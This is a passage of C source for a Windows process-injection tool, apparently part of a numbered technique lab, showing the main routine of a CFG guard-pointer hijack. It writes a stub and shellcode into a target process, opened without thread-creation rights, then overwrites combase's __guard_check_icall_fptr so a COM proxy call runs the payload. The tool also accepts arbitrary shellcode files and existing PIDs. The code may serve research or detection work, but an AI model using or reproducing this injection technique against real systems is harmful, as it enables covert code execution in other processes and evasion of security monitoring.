        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        if (strcmp(victim_mode_name, "com") != 0) {
            fprintf(stderr, "[-] unsupported victim mode '%s' (only 'com' is implemented)\n",
                    victim_mode_name);
            return 2;
        }
        return run_victim(victim_wait);
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    if (shellcode_path == NULL && strcmp(payload_name, "exit_error") == 0 &&
        target_pid != 0) {
        fprintf(stderr, "[-] refusing --payload exit_error with --pid: "
                        "exit_error is only allowed on a self-spawned victim\n");
        return 2;
    }

    printf("[*] Technique 14: control-flow hijacking via data pointers\n");
    printf("[*] required precondition: target has combase.dll loaded and exercises "
           "its CFG-guarded COM proxy/indirect-call path "
           "(lab victim --victim-mode com provides a proxy call loop)\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' "
                            "(try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    if (!sc || sc_size == 0) {
        fprintf(stderr, "[-] no payload resolved\n");
        goto cleanup;
    }
    {
        uint64_t needed = (uint64_t)PAYLOAD_OFFSET + (uint64_t)sc_size;
        if (needed > 0x7FFFFFFFULL) {
            fprintf(stderr, "[-] payload too large (%lu bytes)\n",
                    (unsigned long)sc_size);
            goto cleanup;
        }
        remote_code_size = (SIZE_T)((needed + CODE_PAGE_SIZE - 1) &
                                    ~((uint64_t)CODE_PAGE_SIZE - 1));
    }
    printf("[+] payload: %s (%lu bytes), staged code region %lu bytes\n",
           sc_source, (unsigned long)sc_size, (unsigned long)remote_code_size);

    /* 1. Locate the KnownDll guard pointer in our own process. */
    h_combase = LoadLibraryW(L"combase.dll");
    if (!h_combase) {
        fprintf(stderr, "[-] local LoadLibraryW(combase.dll) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    local_combase_base = (uint64_t)(uintptr_t)h_combase;
    if (!locate_guard_check_pointer(h_combase, &local_guard_ptr, &local_guard_orig)) {
        goto cleanup;
    }

    h_kernel32 = GetModuleHandleW(L"kernel32.dll");
    if (!h_kernel32) {
        fprintf(stderr, "[-] GetModuleHandleW(kernel32.dll) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    local_vp = GetProcAddress(h_kernel32, "VirtualProtect");
    local_ct = GetProcAddress(h_kernel32, "CreateThread");
    if (!local_vp || !local_ct) {
        fprintf(stderr, "[-] GetProcAddress(kernel32!VirtualProtect/CreateThread) failed "
                        "(error %lu)\n", GetLastError());
        goto cleanup;
    }
    vp_addr = (uint64_t)(uintptr_t)local_vp;
    ct_addr = (uint64_t)(uintptr_t)local_ct;
    printf("[+] local combase base=0x%llx kernel32 base=0x%llx\n",
           (unsigned long long)local_combase_base,
           (unsigned long long)(uintptr_t)h_kernel32);

    /* Obtain a target PID. By default spawn our own COM-active victim. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu\n", (unsigned long)target_pid);
        printf("[*] lab victim precondition: --victim-mode com calls "
               "combase!NdrProxyForwardingFunction13 with a fake proxy/vtable "
               "(test harness only)\n");
        if (!wait_for_victim_ready(target_pid, pi.hProcess, MODULE_WAIT_MS)) {
            fprintf(stderr, "[-] spawned victim did not signal combase ready "
                            "within %lu ms\n", (unsigned long)MODULE_WAIT_MS);
            fprintf(stderr, "[-] precondition missing: victim failed to load "
                            "combase.dll or resolve the COM proxy stub\n");
            goto cleanup;
        }
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");

    /* 2. Verify target has combase loaded and resolve the target pointer. */
    if (!find_target_module(target_pid, L"combase.dll",
                            &target_combase_base, &target_combase_size)) {
        fprintf(stderr, "[-] target pid %lu does not have combase.dll loaded\n",
                (unsigned long)target_pid);
        fprintf(stderr, "[-] precondition missing: target must load combase.dll "
                        "and exercise its COM proxy/indirect-call path\n");
        goto cleanup;
    }
    {
        uint64_t off = local_guard_ptr - local_combase_base;
        if (off >= target_combase_size) {
            fprintf(stderr, "[-] guard pointer offset 0x%llx outside target "
                            "combase module size 0x%llx\n",
                    (unsigned long long)off, (unsigned long long)target_combase_size);
            goto cleanup;
        }
        target_guard_ptr = target_combase_base + off;
        printf("[+] target combase.dll base=0x%llx size=0x%llx (local=0x%llx)\n",
               (unsigned long long)target_combase_base,
               (unsigned long long)target_combase_size,
               (unsigned long long)local_combase_base);
        printf("[+] target combase!__guard_check_icall_fptr @ 0x%llx\n",
               (unsigned long long)target_guard_ptr);
    }

    /* Verify the staged stub's embedded kernel API addresses are valid in the
     * target (their owning KnownDll modules are mapped at the same base). */
    if (!verify_remote_function(target_pid, (const void *)local_vp,
                                "VirtualProtect", NULL) ||
        !verify_remote_function(target_pid, (const void *)local_ct,
                                "CreateThread", NULL)) {
        goto cleanup;
    }

    /* 3. Open target without PROCESS_CREATE_THREAD. */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION |
                         SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR stale[MAX_PATH + 64];
        DWORD n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(stale, sizeof(stale) / sizeof(stale[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (DeleteFileW(stale)) {
            printf("[*] removed pre-existing temp marker %ls\n", stale);
        }
    }

    /* Read original target pointer value and inspect its memory. */
    if (!read_remote(h_proc, target_guard_ptr, &target_guard_orig,
                     sizeof(target_guard_orig))) {
        fprintf(stderr, "[-] ReadProcessMemory(guard pointer) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    if (!is_canonical_user_ptr(target_guard_orig)) {
        fprintf(stderr, "[-] target guard pointer value is invalid (0x%llx)\n",
                (unsigned long long)target_guard_orig);
        goto cleanup;
    }
    {
        MEMORY_BASIC_INFORMATION mbi;
        WCHAR mod_name[MAX_PATH];
        int in_mod;
        int is_exec;
        if (VirtualQueryEx(h_proc, (LPCVOID)(uintptr_t)target_guard_ptr,
                           &mbi, sizeof(mbi)) == sizeof(mbi)) {
            original_ptr_protect = mbi.Protect;
            printf("[+] target pointer page: base=0x%llx size=0x%llx protect=0x%lx\n",
                   (unsigned long long)(uintptr_t)mbi.BaseAddress,
                   (unsigned long long)mbi.RegionSize,
                   (unsigned long)original_ptr_protect);
        }
        in_mod = remote_ptr_in_module(target_pid, target_guard_orig,
                                      mod_name, sizeof(mod_name) / sizeof(mod_name[0]));
        is_exec = remote_ptr_is_executable(h_proc, target_guard_orig);
        printf("[+] target guard pointer original=0x%llx (%ls, %s)\n",
               (unsigned long long)target_guard_orig,
               in_mod ? mod_name : L"<unknown module>",
               is_exec ? "executable" : "not executable");
        if (!is_exec) {
            fprintf(stderr, "[-] target guard pointer does not point to executable "
                            "memory; unsupported layout\n");
            goto cleanup;
        }
    }

    /* 4. Stage RX stub + thread wrapper + payload and RW state page. */
    remote_code = VirtualAllocEx(h_proc, NULL, remote_code_size,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    remote_data = VirtualAllocEx(h_proc, NULL, CODE_PAGE_SIZE,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_code || !remote_data) {
        fprintf(stderr, "[-] VirtualAllocEx failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    code_addr = (uint64_t)(uintptr_t)remote_code;
    data_addr = (uint64_t)(uintptr_t)remote_data;
    state_addr = data_addr;

    memset(stub, 0xCC, sizeof(stub));
    stub_len = build_stub(stub, target_guard_ptr, target_guard_orig,
                          vp_addr, ct_addr, code_addr + THREAD_OFFSET);
    if (stub_len > sizeof(stub)) {
        fprintf(stderr, "[-] internal error: guard stub too large (%lu bytes)\n",
                (unsigned long)stub_len);
        goto cleanup;
    }
    memset(thread_wrapper, 0xCC, sizeof(thread_wrapper));
    thread_len = build_thread_wrapper(thread_wrapper, state_addr,
                                      code_addr + PAYLOAD_OFFSET);
    if (thread_len > sizeof(thread_wrapper)) {
        fprintf(stderr, "[-] internal error: thread wrapper too large (%lu bytes)\n",
                (unsigned long)thread_len);
        goto cleanup;
    }

    code_buf = (BYTE *)malloc(remote_code_size);
    if (!code_buf) {
        fprintf(stderr, "[-] out of memory for staged code buffer\n");
        goto cleanup;
    }
    memset(code_buf, 0xCC, remote_code_size);
    memcpy(code_buf + STUB_OFFSET, stub, stub_len);
    memcpy(code_buf + THREAD_OFFSET, thread_wrapper, thread_len);
    memcpy(code_buf + PAYLOAD_OFFSET, sc, sc_size);
    if (!write_remote(h_proc, code_addr, code_buf, remote_code_size)) {
        fprintf(stderr, "[-] WriteProcessMemory(code) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    free(code_buf);
    code_buf = NULL;

    if (!VirtualProtectEx(h_proc, remote_code, remote_code_size,
                          PAGE_EXECUTE_READ, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(RW -> RX) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    {
        DWORD zero_state = STATE_IDLE;
        if (!write_remote(h_proc, state_addr, &zero_state, sizeof(zero_state))) {
            fprintf(stderr, "[-] WriteProcessMemory(state) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
    }
    printf("[+] staged guard stub=0x%llx (%lu bytes), thread wrapper=0x%llx "
           "(%lu bytes), payload=0x%llx (%lu bytes, RX)\n",
           (unsigned long long)(code_addr + STUB_OFFSET), (unsigned long)stub_len,
           (unsigned long long)(code_addr + THREAD_OFFSET), (unsigned long)thread_len,
           (unsigned long long)(code_addr + PAYLOAD_OFFSET), (unsigned long)sc_size);
    printf("[+] staged state marker at 0x%llx (RW)\n",
           (unsigned long long)state_addr);

    /* 5. Overwrite the KnownDll guard pointer with the staged stub. */
    pointer_patched = 1;
    if (!write_pointer_value(h_proc, target_guard_ptr, code_addr + STUB_OFFSET,
                             &old_protect)) {
        goto cleanup;
    }
    printf("[+] __guard_check_icall_fptr: 0x%llx -> 0x%llx\n",
           (unsigned long long)target_guard_orig,
           (unsigned long long)(code_addr + STUB_OFFSET));
    printf("[*] waiting up to %lu ms for a CFG-guarded COM proxy call to trigger "
           "the stub\n", (unsigned long)timeout_ms);

    /* 6. Wait for the target's COM proxy activity; stub restores pointer and
     * spawns the payload thread. */
    start_ms = GetTickCount();
    for (;;) {
        uint64_t cur_ptr = 0;

        if (!read_remote(h_proc, state_addr, &state, sizeof(state))) {
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
            }
            break;
        }
        if (pointer_patched &&
            read_remote(h_proc, target_guard_ptr, &cur_ptr, sizeof(cur_ptr)) &&
            cur_ptr == target_guard_orig) {
            pointer_patched = 0;
            printf("[+] guard pointer restored by stub to 0x%llx\n",
                   (unsigned long long)target_guard_orig);
        }
        if (state == STATE_DONE) {
            break;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            break;
        }
        elapsed_ms = GetTickCount() - start_ms;
        if (elapsed_ms >= timeout_ms) {
            break;
        }
        Sleep(POLL_MS);
    }

    if (state == STATE_DONE) {
        elapsed_ms = GetTickCount() - start_ms;
        printf("[+] payload completion marker observed (state=DONE) after %lu ms\n",
               (unsigned long)elapsed_ms);
    } else if (process_exited) {
        printf("[+] target process exited during payload execution, exit code=%lu\n",
               (unsigned long)process_code);
    } else {
        fprintf(stderr, "[-] payload trigger timed out after %lu ms (state=%lu)\n",
                (unsigned long)timeout_ms, (unsigned long)state);
        if (state == STATE_RUNNING) {
            leave_remote = 1;
            fprintf(stderr, "[-] payload still running; leaving staged buffers at "
                            "code=0x%llx data=0x%llx\n",
                    (unsigned long long)code_addr, (unsigned long long)data_addr);
        }
    }

    /* 7. Confirm/wait for pointer restoration (the stub usually already did it). */
    if (pointer_patched && !process_exited) {
        int already = 0;
        if (ensure_pointer_restored(h_proc, target_guard_ptr, target_guard_orig,
                                    code_addr + STUB_OFFSET, &already)) {
            pointer_patched = 0;
            if (already) {
                printf("[+] verified guard pointer restored to 0x%llx\n",
                       (unsigned long long)target_guard_orig);
            } else {
                printf("[+] guard pointer restored by injector to 0x%llx\n",
                       (unsigned long long)target_guard_orig);
            }
        } else {
            fprintf(stderr, "[-] failed to restore guard pointer; leaving staged "
                            "buffers allocated\n");
            leave_remote = 1;
        }
    }
    if (!process_exited && !leave_remote) {
        Sleep(SETTLE_MS);
    }

    /* 8. Verify embedded payload side effects. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR path[MAX_PATH + 64];
        DWORD n;
        if (state != STATE_DONE || process_exited) {
            fprintf(stderr, "[-] create_temp_file payload did not complete cleanly "
                            "(state=%lu, exited=%d)\n",
                    (unsigned long)state, process_exited);
            goto cleanup;
        }
        n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(path, sizeof(path) / sizeof(path[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            wprintf(L"[+] verified temp file created: %ls\n", path);
        } else {
            fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        if (!process_exited) {
            if (WaitForSingleObject(h_proc, timeout_ms) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
            }
        }
        if (!process_exited || process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %s%lu\n",
                    process_exited ? "" : "still running (",
                    (unsigned long)process_code);
            if (!process_exited) {
                fprintf(stderr, ")\n");
            }
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    } else if (result_check && strcmp(result_check, "print_message") == 0) {
        if (state != STATE_DONE || process_exited) {
            fprintf(stderr, "[-] print_message payload did not complete cleanly "
                            "(state=%lu, exited=%d)\n",
                    (unsigned long)state, process_exited);
            goto cleanup;
        }
        printf("[+] print_message payload completed (state=DONE)\n");
    } else if (state != STATE_DONE && !process_exited) {
        fprintf(stderr, "[-] payload execution marker not observed\n");
        goto cleanup;
    }

    if (pointer_patched && !process_exited) {
        goto cleanup;
    }

    /* 9. Check target stability and free staged allocations. */
    if (!process_exited) {
        if (WaitForSingleObject(h_proc, 100) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            if (!(result_check && strcmp(result_check, "exit_error") == 0)) {
                fprintf(stderr, "[-] target exited unexpectedly during stability "
                                "check, exit code=%lu\n",
                        (unsigned long)process_code);
                goto cleanup;
            }
        } else {
            printf("[+] target process still running and stable\n");
        }
    }

    rc = 0;

cleanup:
    /* Always try to restore the pointer on failure paths after patching. */
    if (pointer_patched && h_proc && !process_exited) {
        int already = 0;
        if (ensure_pointer_restored(h_proc, target_guard_ptr, target_guard_orig,
                                    code_addr + STUB_OFFSET, &already)) {
            pointer_patched = 0;
            printf("[+] restored guard pointer to 0x%llx during cleanup\n",
                   (unsigned long long)target_guard_orig);
        } else {
            fprintf(stderr, "[-] cleanup could not restore guard pointer\n");
            leave_remote = 1;
        }
    }

    if (code_buf) {
        free(code_buf);
    }
    if (h_proc && !process_exited && !leave_remote) {
        if (remote_code) {
            VirtualFreeEx(h_proc, remote_code, 0, MEM_RELEASE);
        }
        if (remote_data) {
            VirtualFreeEx(h_proc, remote_data, 0, MEM_RELEASE);
        }
    }
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
